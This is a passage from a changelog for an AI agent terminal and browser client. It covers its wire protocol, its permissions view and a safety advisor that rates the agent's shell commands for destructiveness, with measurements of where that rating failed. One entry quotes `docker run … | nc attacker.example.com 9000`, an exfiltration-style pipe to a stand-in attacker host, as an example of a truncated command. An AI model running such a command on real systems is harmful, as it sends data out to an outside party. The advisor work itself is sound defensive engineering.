  each that moves the item to its next state and a tap on the row itself for the whole of what it
  holds; the permissions view is the rules and what each covers, under the confinement; the events
  view is the session log, by each record's own name.

  The event log is deliberately **not** the terminal's trace. That is a rendering of the records in
  this program's words, and a page writing a second set of them would be a vocabulary to keep in
  step with one nobody can see from the other end - so what it shows is the record, which is what
  this page was being sent anyway and the reason the view costs no protocol at all. It keeps the
  last four hundred, which is the terminal's own trace depth and for its reason: the log is
  unbounded and is the session's, and what a page can draw is not.

  The prompt is on the chat and nowhere else, which is where the terminal keeps it - a view that is
  a list of rows has nothing to say to a box that takes a line. A waiting question colours the
  cycler instead of following you about, which is the same thing the tab strip does by going red.
  The order is `Tab::ALL`, down to the event log sitting where the trace does rather than at the
  end where it was easiest to put: somebody who knows one of these two should not have to learn the
  other's habits.

- **The chat follows the context, the way it does at the terminal.** It was append-only, so an item
  taken out of the request stayed on the page that took it out - the state moved on the context
  view and the conversation did not. `App::conversation` is what decides that shape, and it is not
  a rule a page can keep a copy of: an excluded item is gone from the chat and an *elided* one is
  still there in full, because eliding is about what the model is sent and the marker is for it
  rather than for the person. So the records that reshape a conversation - a state change, a
  compaction, an undo, a rewrite - ask for a fresh projection and the chat is drawn from that.

  Not `context.added`, which is the one the page already draws as it arrives; rebuilding on it
  would take away the bubble a model is writing into every time a turn was recorded. For the same
  reason a rebuild that falls during a turn is held until the turn ends, rather than done and
  undone.

- **An elided item was sent to clients as the words it still holds.** The one thing an elision
  means is that the model no longer has them, and the substitution that says so - the projector's
  marker, in the brackets it put round it - was in `ui/tabs.rs`. So the screen was right and every
  client was handed a conversation the model is not having. It is `App::conversation` now, which
  takes the `Going` it needs, and `ui/` is back to deciding nothing; the screen is unchanged, which
  the three chat tests that already covered it confirm.

- **`Attached::trace`: the trace tab, for clients that have no trace.** The page had been given the
  *records* under that name, which was the wrong thing wearing the right label: a record says
  `context.compacted` and carries a `CompactionReport`, and the trace line says what that pass took
  and what it left, in this program's words. A client rendering the records itself would be writing
  a second vocabulary for one session, and it would be the one nobody at the other end can see.

  The gap goes with it, worked out on the session's side, because when there *is* one is a decision
  rather than a format: nothing under a tenth of a second, and nothing after a line that ended a
  wait for a person - however long somebody took to answer a question, it is not a step this
  program spent, and it is reliably the largest figure in the column. `text::waited_since` moved
  out of `ui/tabs.rs` for it, under the rule the rest of that module is there for: a client can
  reach it, so it cannot live behind the feature that draws.

- **`App::cycle`, and `cycle` on the wire: the state ring, in one place.** `space` on the context
  tab moves an item from seen, to a marker where it was, to gone, to seen again - and the ring and
  the notes it writes were in `keys.rs`, where a second client could not reach them. The notes are
  the reason this is a function rather than three commands and a client that knows the order: they
  are read by the *model*, in the brackets the projector puts round them, so a page writing its own
  words for the same act would put two accounts of one thing in front of it.

  Measured, and the answer was not the expected one: reversing the ring fails four tests in the
  screen suite and one of the two new ones. The ring was already well covered; what was not covered,
  and is what the new test is for, is that a client can reach it at all.

- **The page opened with its conversation and its prompt hidden.** The stylesheet reads a class on
  `body` to decide which view is showing and `show` is the only thing that sets it, so a page that
  had never cycled a tab had no class at all - which `body:not(.chat)` reads as *not the chat*. The
  chat and the prompt came back the moment somebody cycled round to chat, which is what made it
  look intermittent. `show("chat")` runs before the stream is opened now, and the invariant it
  keeps is that the class and the view always agree.

  `draw` was the other half of the same shape: the permissions view was its fall-through, so any
  view it did not know about was drawn as the permissions. Named, because a view this does not know
  about is a bug and drawing something plausible at it is the kind that looks like a feature.

- **A streamed answer could be truncated, or arrive behind blank lines.** The page kept whatever
  fragments had arrived as the final text of a turn, and fragments are the half of the stream that
  can be lost: a page that fell behind kept a short answer for good, with nothing to say so. They
  are also what the provider sent byte for byte, so an answer that began with two newlines began
  with two newlines - measured, `'\n\nok'` against a recorded `'ok'`.

  The terminal has neither problem because it does not keep them: `Entry::transient` drops every
  streamed line the moment the turn is recorded, and the chat is read off the context from then on.
  The page does that now - the fragments stay as the live preview they are, and the recorded item
  replaces them when it arrives. A rebuild also keeps the reader where they were rather than
  snapping to the newest line, which matters far more now that one happens every turn.

- **The permissions view drew the rows and left out the policy.** `shell: confined` sat over an
  empty table, which reads as a claim that nothing can happen - and a model had just run `ls`. Both
  halves of the answer were missing, and both are on the tab upstairs. Above the rows: `Careful ·
  anything it has not been told about: ask`, which is what a session actually does and is why the
  model was asked and somebody allowed it; a one-off answer writes no rule, which is why the table
  is still empty afterwards. Below them, the tab's own footer, in the tab's order - the sandbox
  line first, because it is the one thing there that is not negotiable, and then the count of what
  is not listed. And the tab's empty-state prose, which says in as many words that an empty list is
  not a permissive one, and that path rules bind `fs` and deliberately not `shell`: a command names
  its files inside a string, so what holds it to a boundary is the sandbox rather than a rule here.

  `Attached::policy` and `Attached::untold` are what carry it. A list of decisions is not a policy,
  and a client drawing the rows alone was answering "what will this session allow" with whichever
  part of the answer somebody happened to have given already.

- **The header lost the session's name and found its lines.** The name is a timestamp, which is the
  one thing up there nobody reads twice and the widest thing on a phone; it is still what the record
  is filed under, what `/save` writes and what `setup` says. And `--line` - every border on the page,
  from the header to the box you type in - was two shades off the background, which is a hairline on
  a good monitor and nothing at all on a phone in daylight. About 2:1 against the background in
  either scheme now.

- **A blinking mark in the corner, and it is the whole of what the bar says about a turn.** A turn
  can be a minute of nothing arriving - a model thinking, a command running, a provider gone quiet -
  which from a phone is indistinguishable from a page whose connection died. `working…` and
  `reconnecting…` were words beside it that said what the dot was already saying, and cost the row
  the width that made it wrap; the two states are a colour on the one dot now, the colour a call is
  drawn in and the colour a refusal is. It honours `prefers-reduced-motion` by holding still, which
  says the same thing.

### changed

- **The rubric's three levels are short again, and the length was measured rather than judged.**
  They had grown into three long sentences naming the operations and repeating "once it has
  finished". Against the smaller of the two engines that is not a subtle cost: `ls` came back
  with its distribution spread across all three levels, 0.39 on the top one, where against the
  short levels it is 0.84 on the level it belongs to. The *score* was right either way - what a
  long rubric cost was the confidence, and an answer nobody is sure of is one this program will
  not draw green, so every command came out yellow.

  The `cd` fix is kept whole: the bottom level still names moving about and still asks for
  nothing left changed. What went is the elaboration around it. This is the convention about
  length doing real work rather than being a matter of taste, and anything added back should be
  measured the same way - `contrib/laya_advisor.py --probe` is what measures it.


- **The rubric's bottom two levels turn on what a command *leaves* changed, not on whether
  anything changed while it ran.** `cd src` changes the working directory, and asked the old way
  it landed on the middle level for it - a yellow line on one of the commonest things an agent
  writes, which is a yellow line nobody reads. In this program a `cd` does not even change
  anything durable: every call is its own `sh -c`, so the next one starts in the working
  directory again.

  So the bottom level names moving about among the things that qualify and asks for nothing left
  changed once the command has finished, and the middle one asks for something still changed
  after it - a file, a package, a setting. The band `Rating::Reads` is read back as is now
  `looks, and leaves nothing changed`, where it was `reads and reports`; a client draws the
  words it is sent, so nothing else has to change with it. The top level is untouched.

  It matters more now that a command is placed stage by stage: a `cd` used to be a clause inside
  a reading of a whole command line and is now a stage put on the rubric on its own.

- **`tools::joints` says where one stage of a command line ends and the next begins, and is no
  longer behind `tui`.** It was `ui::text::joints`, beside the panel that colours a command's
  `|`, `&&`, `||` and `;` and reachable by nothing else. Where a command comes apart is a fact
  about the command rather than about drawing it, and a session with no screen could not ask -
  which is every headless one, and anything in `tools` that reads a command before it runs. It
  is `pub` now, so a client drawing its own permission panel gets the same reading the terminal
  gets rather than a second one.

  Nothing about the scan changed, its tests moved with it, and what it declines to answer is
  still the interesting half: a quoted separator, a joint inside `$(…)`, a `;;` ending a `case`
  arm, a lone `&`, and any command with a newline in it, since what is inside a heredoc is
  arbitrary text.

- **`examples/phone.rs` takes the program's own arguments, every one of them.** The session it
  assembles is the program's session, and it was assembled from two positional words: a listen
  address and a model, which it defaulted to `openai/gpt-4o-mini` — the thing `--model` stopped
  doing this release, still being done one directory away. There was no way to ask it for
  `--advise`, a system instruction, a tool, a path rule or a settings file.

  `Args` moves out of `main.rs` into `kamchatka::args`, with the three steps that turn one into a
  session beside it: `Args::given` reads the command line and fills it in from a settings file,
  `Args::setup` is the `Setup` it describes, and `Args::provider` is where its requests go. What
  stays in `main.rs` is what is genuinely the program's — which loop drives the session, where the
  record is written, and the refusal that `--connect` assembles nothing. Anybody building a session
  of their own on this crate gets the same three.

  Where the *page* listens is the one thing that is not an argument: the positional is the first
  message now, and `--serve` already names the session's own socket. It is `KAMCHATKA_PHONE_LISTEN`,
  loopback unless it says otherwise, and `--serve` or `--connect` on that command line is refused
  rather than ignored.

- **A session started without `-m` picks no model, and says so.** There used to be a default -
  `openai/gpt-4o-mini`, or `gemini-3.6-flash` with `--gemini` - so a first run talked to whatever
  this program's author had picked, at the person's expense and with nothing saying the choice was
  not theirs. Now the session starts all the same, with the address and the key settled, and the
  kernel is handed no provider at all until `/model` picks one.

  That state is the runtime's own, rather than a flag this program keeps: `model_info()` answers
  `None`, so a turn is `Error::NoProvider` and cannot become a request naming nothing. What the
  program adds is the three places a person reads it - a line at startup, a placeholder where the
  name goes in the corner rather than one chunk fewer, and a refusal from `App::start_turn` naming
  the command that ends it, which is where every way of starting a turn goes through. A message
  typed before a model is picked stays in the context and is asked of the model picked afterwards.

- **`attach` says which session it is resuming, and which version of the wire it speaks.** Two
  fields, both on the one message, and both are here before anybody needs them because neither can
  be added once two ends are deployed - `RUNNING.md` recommends reaching a session with `ssh -L`
  from another machine, which is exactly where two installed versions meet.

  `session` is what keeps a watermark out of the wrong session. A session restarted at the same
  address has a log of its own, and a number from the one before it is either too large - refused
  already - or perfectly plausible, at which point a client drew one session's records under
  another session's conversation with nothing anywhere saying so. The refusal is named `attach`
  rather than reported as the connection's, because it is the one failure a client can do something
  about: `--connect` puts down what it was holding and comes back with no watermark, where before
  it sent the same impossible resume every time it reconnected and gave up after a minute on a
  session that was there. `examples/gateway.rs` remembers the name off the first projection, so the
  browser keeps its resume with no client code at all.

  `version` is refused when the session does not know it and served when it is older and known, so
  a mismatch is a sentence rather than a parse error and sixty seconds of retries. A client that
  does not say is version 1, which is what everything written against this wire before the field
  existed speaks. The refusal is named `version` rather than `attach`, because attaching afresh
  cannot mend it. `Attached` carries the number back the other way for the same "before anybody
  needs it" reason: a client learns what the session speaks from the first thing it is handed,
  rather than by being refused to find out. Serving an older client is the half that is not
  machinery yet and is in `POSTPONED.md`, since nothing can exercise it while the number is 1.

- **`Command` and `Message` each have a variant for what this build has no name for, and the rule
  is ignore what you do not know.** Without it, one new message on a session's side turned every
  older client into a parse error, a closed connection, sixty seconds of retries and an exit - for
  a session that was working perfectly. A client reads the unknown one, prints nothing, and carries
  on with the records, which are what carry what happened. An unknown *command* is answered with a
  `failed` rather than by closing the connection, because a client that sent something is owed
  exactly one answer whether or not this end knows what it was.

  `examples/gateway.rs` reads the wire as JSON and passes it on rather than parsing each message
  into this build's own enum and writing it out again, which would turn everything a later session
  said into `unknown` on the way past. What a relay has to understand is the tag and one number.

  The wire types - `Attached`, `Line`, `Listed`, `Stanced`, `Tracing`, `Printed` - are
  `#[non_exhaustive]`. The convention is that it goes on every struct this workspace answers with
  and nothing outside it builds, and these are the ones where it pays: a field is what they grow.

- **`--connect` silently ignored every other argument.** `kamchatka --connect unix:/x -m "a
  question"` connected and dropped the message on the floor, and `--headless --connect` took the
  flag and ignored it. A client assembles nothing - the model, the key, the tools, the sandbox and
  the context all belong to whoever is serving - so anything else on that command line is a thing
  that will not happen, and it is named rather than counted. Read off the matches rather than
  declared as `conflicts_with_all`, because the list would be every argument this program has and
  two of them are behind features.

- **A refused socket file did not say which kind it was.** `Drop` is the only thing that takes one
  away, so a session that was killed leaves a path every later `--serve` refuses for ever - and the
  refusal read the same as the one for a socket a session is using right now. They want opposite
  things done about them, so it connects and says which it found: attach to that one, remove this
  one.

- **A line the gateway would not take vanished off the page.** `examples/browser.html` threw the
  `fetch` response away, so a `409`, a `502` and a dead network all looked like a command that
  worked - and the typed line was already drawn, with the box already emptied. It says what the
  gateway answered, takes the drawn line back, and puts the words back in the box, which is what
  somebody wants after a line that did not send.

- **A browser reconnecting under the same tab id had its stream removed by the old one.**
  `examples/gateway.rs` dropped its tab from the map when its relay ended, without looking at
  whether the entry was still that relay's. A half-open TCP - the case the keepalive exists for -
  meant the new stream's entry went instead, and `POST /do` answered `409 no such tab` to every
  line typed until the browser reconnected again.

- **The first line of a request had no cap on it.** `MAX_HEAD` was checked against the header lines
  below it, after each had arrived, so a peer that sent a request line and no newline was read into
  memory for ever - the shape `MAX_LINE` had in the protocol, in an example.

- **`examples/attached.rs` never flushed a fragment**, so the streaming it exists to demonstrate
  arrived a line at a time, which is what not streaming looks like. The suites take the binary's
  path from `CARGO_BIN_EXE_kamchatka`, which cargo sets for exactly this and which knows about
  extensions and profiles.

- **`MAX_LINE` was checked after the frame had been read, against the one case it names.** Its own
  doc says what it defends against is a peer that never sends a newline, which would otherwise be
  read into memory for ever - and that was the case it could not catch, because
  `Lines::next_line` grows its buffer until a newline arrives and the check ran on what came back.
  `protocol::Frames` holds the part-read frame itself and stops as soon as there is too much of it.
  It is cancel-safe for the same reason `Lines` is, which both loops that read commands need: the
  part-read frame lives in the reader rather than in the future.

  **The reading side owes the limit and the writing side does not**, which is now said where the
  constant is. Nothing caps what a session writes, so one `context.replaced` over 32 MB is written
  by the session, refused by every client, and met again on every resume - which locks everybody
  out for the rest of the session. That is in `POSTPONED.md` with what would close it, along with
  arbitration between clients, and a client command that awaits the endpoint holding the whole
  session loop.

- **<kbd>ctrl+c</kbd> was subscribed to once per turn round each loop, and deaf between them.**
  `tokio::signal::ctrl_c()` is an `async fn`, so naming it in a `select!` builds a new subscription
  every iteration and drops it with the future - and its own documentation says the future
  completes on the first press *after* the initial poll. A signal delivered between one iteration
  finishing and the next poll is not late, it is gone: the handler sets a flag, the driver
  broadcasts to whoever is listening, and a receiver made afterwards starts from the present. What
  makes it worth closing rather than noting is that all three loops read a *second* press as "leave
  now", and the press that lands in the window is the second one, arriving while the first is still
  being handled. `stopping::Stopping` subscribes once and all three hold one.

- **A hidden turn read as one hidden thing per line it used to have.** `App::conversation` put the
  marker on every line an elided item produced, so a turn that was a thought, a sentence and two
  calls became four identical markers. The pane dims the block, so the repeats read as one there
  and the substitution was a faithful port of what it did - but a client drawing rows has nothing
  to draw them as but four rows, and the marker stands for the item. It is one line now, in the
  item's own place and the item's own voice: a turn that opened with a thought put its `reasoning`
  line first, so taking that line's speaker drew the marker for the whole turn as a hidden
  *thought*, where what went was a thought, a sentence and two calls.

- **A headless run that was never asked to take <kbd>ctrl+c</kbd> took it away from whoever was.**
  Subscribing once rather than once per turn round the loop closed the window a press could fall
  into, and moved the subscription out of the `select!` branch that was gated on
  `Headless::stops_on_ctrl_c` - so it happened whether or not anybody had asked. A subscription is
  what installs the process-wide handler, and it installs it for the life of the process: the
  handler went in, the branch never polled it, and SIGINT reached nothing at all. `cargo run
  --example recorded` and the suites were ctrl+c-proof. The other half was worse for an embedder,
  because the driver that subscription needs comes with the io driver: a host on
  `new_current_thread().enable_time()` could drive `Headless` and now panicked in it, over a flag it
  had opted out of. The subscription follows the flag again, and a run without one waits on a future
  that is never ready - which is what the deadline branch beside it already does.

- **The gateway capped its request line and not the header lines under it.** `examples/gateway.rs`
  read the first line through a `take` and went back to a bare `read_line` ten lines down, so a peer
  that sent a well-formed request line and then a header with no end to it was read into memory for
  ever - the same bug, in the same function, and the note above the fix said it was finished. Every
  line of the head is read through what is left of `MAX_HEAD` now, and the question after each read
  is the same one: whether a newline arrived, or the allowance ran out.

- **A refused version was retried until the client gave up, and then blamed the silence.**
  `--connect` treats a refused attach as something to start afresh from, which is right for the
  watermark it was written for and wrong for a version: the next attempt says the same thing and is
  refused for the same reason, so the client spent a minute on it and exited with `the session has
  not answered for 60s` - which is the one thing that had not happened. It answered immediately,
  with a sentence saying which end was older. The refusal is named `version` rather than `attach`,
  and the client leaves on it with the session's own words.

- **A message this build had no name for did not count as an answer.** `Message::Unknown` is the
  rule "ignore what you do not know", and a client that ignored it entirely was one whose count of
  answers owed never came back down - so the first time a newer session answered a command with a
  variant this build lacks, stdin closing stopped detaching and the session going quiet stopped
  ending it, for the rest of that connection. That is the exact hole the forward-compatibility work
  was for, with the new escape hatch around it. An unknown message is counted as an answer now, on
  the grounds that a client owed one and handed something it cannot read has, as far as it can tell,
  been answered: `Unknown` carries no payload, so there is nothing else to go on. It is a decision
  about which way to be wrong, and the cost is a client that leaves a beat early on a message it
  could not have printed.

### fixed

- **`examples/phone.rs` lost the session on `/restart` and on `/quit`.** It wired a session and
  waited for `Server::run` to return, which it does on either, and the process ended with the
  session in memory and nothing on disk: the record every run of the program writes was
  `main.rs`'s and not the library's. It loops the way `main.rs` does now. `/restart` writes the
  session out and puts a fresh one behind the same socket, which the page comes back into by
  itself, and `/quit` writes the last one out and says where.

- **The two advisor tests that read the engine's stderr wait for the lines they assert on.**
  `what_the_engine_says_about_itself_is_captured_rather_than_printed` waited for the first line
  the shim wrote and asserted on the second, and the "not ready, then ready" test asserted on the
  ring as soon as the probe was answered. The ring is filled by its own task, and on Windows the
  pipe is read on a blocking thread that returns as soon as it has anything, so lines the child
  wrote before answering land in the ring one wake-up at a time after the answer - which is the
  race the Windows job lost. Both now wait for the count of lines the shim wrote, with the same
  budget the other waits in that file have.

- **The pty test for the drawn restart is gated on `tui` as well as on the platform.**
  `a_restart_on_the_drawn_loop_lets_go_of_its_clients_too` asked for `target_os = "linux"` and
  nothing else, so a screenless build ran it against a program with no `drawn` loop in it: the pty
  landed on `Server::run` and the guard written for exactly that case failed the run. Both
  configurations CI builds without a screen went red on it, and a whole-workspace run with every
  feature on - which is what a release is checked with - cannot see either of them. The rest of
  `tests/remote.rs` still runs in all three.

- **`restart_writes_the_session_out_and_starts_another` is `#[cfg(unix)]`,** like every other
  test that spawns the binary. It was not, and `common::program` is - so the Windows job did not
  compile `tests/headless.rs` at all. The gate is the test's own isolation as much as the helper:
  it points the child at a `TMPDIR` of its own and counts what landed there, and Windows reads
  `TMP` and `TEMP` instead.

- **The chat property survives a sequence that undoes the whole conversation.** Four undos take
  back both questions and both answers, and the next move aimed at an item picked one out of an
  empty context by remainder - a division by zero, and a panic the macOS job drew. The seed is
  random by design, so any job could have. With no row on the context tab to press a key on, a
  move aimed at an item now does nothing, and the empty chat it leaves is checked like any other.

- **Every question the advisor is asked now names the part of the state it is about.** A System
  One engine is handed the state as one object and the question as another, and nothing tells it
  which part of the state the question concerns unless the question says so - the open engines'
  own presets all name their field, and these named none. So the verdict and the irreversibility
  question name `arguments`, and the rubric names `cmd` and `stage`.

  Measured against `laya`, which is the one that needed it: over thirty destructive commands the
  verdict went from 7 `deny` to 15, and from one answer clearing the confidence threshold to
  three, with ordinary work answered exactly as before. Against `jev` it is a wash in the same
  direction - it was already reading the state right. Neither engine got worse at anything
  measured.

  The state itself is unchanged, and deliberately: flattening it so the command sits at the top
  level helps `laya` further and makes `jev` slightly worse, and `jev` is the engine the feature
  is written for. What leaves the machine is exactly what left it before.

- **`--probe` sends the state the program sends, and both of the requests it makes.** The rubric
  was copied into the shim and pinned by a test; the *state* was not, so the probe put a bare
  command line to the engine where the program puts the whole call. That is an easier question,
  and the gap between the two answers was wide enough to be written down in `advice.rs` as a
  measurement about the rubric's length. That note is withdrawn - the length stands on the toll a
  model pays for every request, which needs no measurement.

  The probe now builds its state through the same shape `advice::state` does and asks both the
  gate's pair and the rubric, so a report from it is about the session somebody is actually
  running. `the_probe_asks_the_question_the_program_asks` checks the instructions and the state's
  keys against the constants rather than against a second copy, and fails on either drifting.

- **The rubric's top band is asked twice, as a position and as a claim, and the worse answer is
  drawn.** An ordinal `score` is the primitive laya's own card lists under its honest limits as
  the weakest, and asking the same reading as a `noul` finds four more destructive commands of
  thirty with one fewer false alarm. `jev` is the other way round: it reads the rubric almost
  perfectly and loses four when the rubric is taken away. So neither is replaced - both are asked
  in the same request and folded with the `Rated::worst_of` that already existed for the stages.

  Measured over sixty labelled commands: laya draws 21 of 30 destructive commands red where the
  rubric alone drew 16, and `jev` draws exactly what it drew before, down to the count. The one
  error that matters - a destructive command drawn green - stays at one for `jev` and zero for
  laya, where swapping the rubric out for the claim would have taken `jev`'s to three.

  It costs a question and not a round trip, since both engines answer every question in a call in
  one pass. Nothing about the disclosure changes: the same state goes, once.

- **The local advisor's shim took three of laya's defaults that are not for this shape of
  question.** Its model card documents all three; the shim had none of them.

  Its **temperatures** are refitted. The card says in as many words that the checkpoint ships
  over-confident and that one temperature per question type and option count must be refitted on
  your own data before the probabilities mean anything - the shipped numbers were fitted on its
  domain. On this one the three-option `choice` was about twice too flat, so a refusal could not
  clear the confidence a caller compares against and every refusal became a question instead.
  `contrib/laya_fit.json` is sixty labelled commands, `--fit` recomputes the numbers from it and
  prints the working, and both are committed so the constants are somebody's to check rather than
  numbers that appeared. A temperature moves confidence and never the answer, and the one error
  that costs anything - a confident refusal of ordinary work - stays at zero across the fit set.

  The **token budget** is 512 for the question and 1024 for the sequence, where the checkpoint
  ships 192 and 512. A stage of a command line travels in the question, so a long one was cut
  there at 144 tokens with no marker: `docker run … | nc attacker.example.com 9000` reached the
  model as `… | nc attacker.example`, which is a different command from the one being asked about.

  And the **checkpoint is chosen by script alone**. laya's router also guesses the language of
  Latin text from stopwords - best-effort by its own card, and meaningless on a command line,
  where `python -c 'import os, sys'` reads as Portuguese because `os` is a Portuguese stopword and
  goes to a checkpoint that card rates worse on English.

  Measured end to end over those sixty commands, the gate now reaches a real refusal on nine of
  thirty destructive ones where it reached none before, with no ordinary command refused. That is
  not a good advisor and the card says why: laya is a base to specialise, and its own
  typed-decisions score for this checkpoint is below the majority-class baseline. `--advise`
  against the hosted model remains the one to use where there is a key for it.

- **The advisor's first notice reached a terminal the screen then cleared.** `Args::advised`
  drained the queue at startup and printed it with `eprintln!`, on the reasoning that there was
  no screen yet - but the screen arrives at once and clears it, so the line went where nobody
  could read it *and* was gone from the queue the session reports from. What was lost was
  exactly a local advisor's first notice, which is the one saying it is not ready yet.

  The drain is gone; the session reports all of them. That polling is newer than the drain was,
  which is how the two came to overlap.

- **The advisor's own notices reach the session, and a local one says when it is ready.** Only
  `Args::advised` ever asked for one, at startup, so an advisor that started failing mid-session
  failed silently - true of the hosted one since it existed. `App::on_event` and the drawn
  loop's tick now poll it beside the provider's, and `App::advisor` is held whenever there is an
  advisor rather than only in a build that rates commands: whether the thing is *working* is not
  a rating concern.

  What that surfaces first is a local engine starting, and it is two lines: that the advisor is
  not ready yet, and then that it is. Reporting what the engine writes about itself was the
  first attempt and is unreadable - a downloader draws a progress bar by rewriting one line with
  carriage returns, so a session filled up with `Fetching 38 files: 0%|    |`. Those lines are
  kept for the failure they would explain and are not reported.

  The second line means the engine *answered*, not that it printed a word. It is asked one
  trivial question as soon as it starts and readiness is that coming back, so a shim that cannot
  answer is found before a permission question depends on it rather than at the first `y` -
  which is the startup check `Jev::probe` gives the hosted one and a local one had none of.
  Reading a word like `ready` out of the child's output would have been matching a magic string
  in a program this does not own.

- **A local advisor rated every command yellow, `ls` included, at 1% confidence.** The rule that
  produced it is right: kamchatka will not draw a reading nobody is sure of green, because a
  spread distribution over a safety rubric is not evidence that a command is safe. The input was
  wrong. laya's `confidence` is its own quantity rather than how concentrated the distribution
  is, so `ls` - correctly scored near zero, "it only looks" - arrived with a confidence of about
  the same number and was lifted off green for it.

  The fix is in `contrib/laya_advisor.py`, which is the adapter and was behaving like a pipe.
  The two engines agree on the question shape and not on the answer: laya keys its answers by
  the primitive and sends no `type` at all, which the documented shape requires. So the shim now
  builds each answer from the question it asked - which is the authoritative source for the type -
  and computes confidence from the distribution, which is what the caller means by the word.
  `ls` comes back at 0.97 and is green.

  `--probe "<command>"` prints what laya answers verbatim beside what the shim makes of it;
  `--selftest` checks the translation against laya's own recorded answer for `ls` with no
  checkpoint needed, and `cargo test` runs it.


- **`examples/jev_assisted_compaction` runs on the key the advisor actually accepts.** It asked
  for `TYPESAFE_API_KEY` and built its own `Jev::latest`, while `--advise` and the advise suite
  both go through `endpoint::advise::connect`, which takes TypeSafe's key *or* `KAMCHATKA_API_KEY`
  and picks the endpoint and the model to match. So the one example about the advisor was the one
  thing a person with an OpenRouter key could not run. It goes through the same path now, and the
  line about what the advice cost names whoever answered rather than saying TypeSafe whoever did.

- **The chat in a browser follows the context again after a command has been typed.** A line
  handed in from the page is drawn at once and put on a list of lines waiting to become context
  items, which the `context.added` record then claims one at a time. A slash command never
  becomes an item, so every `/` anybody typed left an entry on that list for good - and the chat
  rebuild is held back while anything is on it, because a rebuild would take away a message that
  is not in any projection yet. So the chat stopped following the context from the first command
  of the session: an item edited afterwards read as it used to until the page was reloaded, which
  is what emptied the list. Only messages go on it now.

- **The on-screen keyboard stops landing on top of the prompt.** Two things were missing, one on
  each side of the problem. `interactive-widget=resizes-content` in the viewport meta asks the
  browser to shrink the *layout* viewport as well as the visual one, which is what makes ordinary
  flow put a footer above the keyboard rather than under it; the default, `resizes-visual`, leaves
  every viewport unit answering "the whole phone". Chrome 108+ and Firefox 132+ honour it, and
  Safari ignores it - iOS resizes neither the layout viewport nor `dvh`, which is why the script
  is still there.

  The script was reading only how *tall* the visual viewport is, and a keyboard also slides it
  down the layout viewport. `--lift` is how far, and without it the page came out the right
  height in the wrong place: measured on a 390×844 phone with a 336px keyboard and a 120px
  offset, the prompt sat at 508 with the visible part ending at 628, so the header was cut off
  the top and there was a strip of nothing under the prompt. It sits at 628 now.

  A keyboard also *animates*, and the first size a browser reports is measured part of the way
  through it - which is the prompt ending up under the keyboard by the difference. The fit is
  re-taken three times over half a second after a box takes the focus.

- **The advisor's rating reaches a browser, where it used to stop inside the process.** A build
  with `shell-advisor` in it, started with `--advise`, served a page exactly what a build without
  it served: the advisor ran, tightened the verdicts it was there to tighten, and the green,
  yellow or red band that is the whole point of the feature was drawn only by the terminal's own
  overlay. It travels beside the questions now, as `protocol::Attached::rated`, and the page draws
  the same three colours from it.

  The band is `Rated::shown` rather than the score, so a browser and a terminal cannot disagree
  about a command; the words come down the wire with it rather than being reworded at the other
  end; and the confidence goes beside it, because a yellow that means "this changes something" and
  a yellow that means "nobody could tell" are not the same warning.

- **A piped `--connect` left the question it raised unanswered, and the session waiting on it.** A
  turn paused on a permission question is not running, so the session reports `busy: false` while
  the kernel sits in `Deciding` - and the client read that as the end of the turn. `printf 'run
  ls\n' | kamchatka --connect` printed the question, detached, and exited `0` after two seconds,
  leaving a served session blocked on an answer that could no longer come from anywhere for as long
  as the process lived. From the other end it read as the client freezing mid-turn.

  A question is not rest, so the client waits for one; and once its input has closed there is
  nobody left to ask, so it answers what is still open itself and says which question it answered
  and how. That is `--on-ask`, the same flag and the same two words `--headless` has always taken,
  and it defaults to `deny` for the reason it does there: a run nobody is watching should not be
  able to do a thing nobody allowed. It is the one argument `--connect` now takes beside the
  address, because it is the one that is not a fact about somebody else's session.

- **One oversized record locked every client out of a session for good.** `context.replaced` is
  the only event that carries content, nothing caps what a session writes into its log, and a
  client resumes by sequence - so a rewritten tool result over `protocol::MAX_LINE` was refused by
  every client, on every attempt, for the rest of the session. It came back to the same record,
  retried for a minute and left.

  A record over the cap now goes out as `Message::Oversized`, carrying its sequence and how many
  bytes it would have been. The client takes that sequence as seen and carries on, so what it has
  is a hole it knows the size and position of rather than a closed connection; `Command::Inspect`
  is where the content is when somebody wants it, which is already how content is fetched on
  demand. Raising the number was never the fix - it moves the size of the thing that breaks.

  Writing the test for it found the other door, which is not closed: a context item that is large
  *now* makes the projection itself too long, and a projection cannot be skipped. `POSTPONED.md`
  has it.

- **A client's command stopped the session hearing its own kernel.** `Server::run` applies a
  command inside its own `select!`, so while `/models` waited on an endpoint that had gone quiet
  the loop read nothing from the kernel's broadcast - and that channel drops what nobody took. What
  this loop reads it for is `App::trace`, which `Attached::trace` hands to every client that
  attaches afterwards, so one slow command gave everybody who arrived later a trace full of holes
  and nothing anywhere said so. Both loops that can serve a session - the one with a socket and the
  one that also draws - now read the stream while they wait.

  Only the events, which is the answer to a longer version of this. A connection waits in the
  listen backlog, an outcome in an unbounded channel and a `ctrl+c` in its own stream: all of them
  arrive late either way and none is dropped. What is still true is that one client's command is
  answered before the next one is, because answering anybody needs the session and there is one of
  it; `RUNNING.md` says so where somebody running `--serve` will read it.

- **Text a terminal draws two cells wide was measured as one.** Everything deciding what fits -
  `refit`, `fold`, `split_to_fit`, `clip`, `markdown`'s `fit` and the context pane's label
  column - counted characters, and a terminal counts columns. So a row of CJK, of fullwidth Latin
  or of emoji was built twice as wide as the pane it was built for, and a `Paragraph` that does
  not wrap drops the right-hand end of a row like that. The dropped end is not reachable by
  scrolling either: it was never put in a row to scroll to. An answer, a code block and the
  arguments in a permission question were each losing about half of themselves.

  Every measurement now goes through `ui::text::columns`, and splitting moved to grapheme
  clusters with it, because half of a wide character is not a character and an `é` written as a
  letter and a combining accent is two characters in one cell. The clip counts the ellipsis as
  the column it occupies, so what comes back is never wider than what was asked for - and where a
  box has no room for one grapheme and an ellipsis both, the ellipsis wins, since a reader can act
  on *something was cut* and cannot act on one character of what.

  The other half is padding, and `{:<width$}` has no idea what a column is: a label of eight wide
  characters in a column eight wide was given no padding and took sixteen cells, which pushed
  every column after it along and dropped the last one off the row. `ui::text::pad` builds those
  cells instead, and the context pane and the permissions pane use it.

- **A model change reached nobody.** `/model` and `/provider` finish inside the `Dialect` the kernel
  already holds rather than by replacing the kernel's provider, so the slot never changes,
  `model.changed` is never emitted, and the switch is in no record. Every projection was right,
  because it asks the provider; nothing between two projections was. A browser's header went on
  naming the model it attached with, and a second client was never told at all.

  `Message::Model` is the fix and it is the rule `Message::Busy` already states: on the wire because
  it cannot be worked out from the records, broadcast on a change because the program has one voice.
  The page reads the header from all three places it can learn one now - the projection it attached
  with, a fresh projection, and this - where it only ever read the first. Making it a *record*
  instead is where it belongs and is in `POSTPONED.md`.

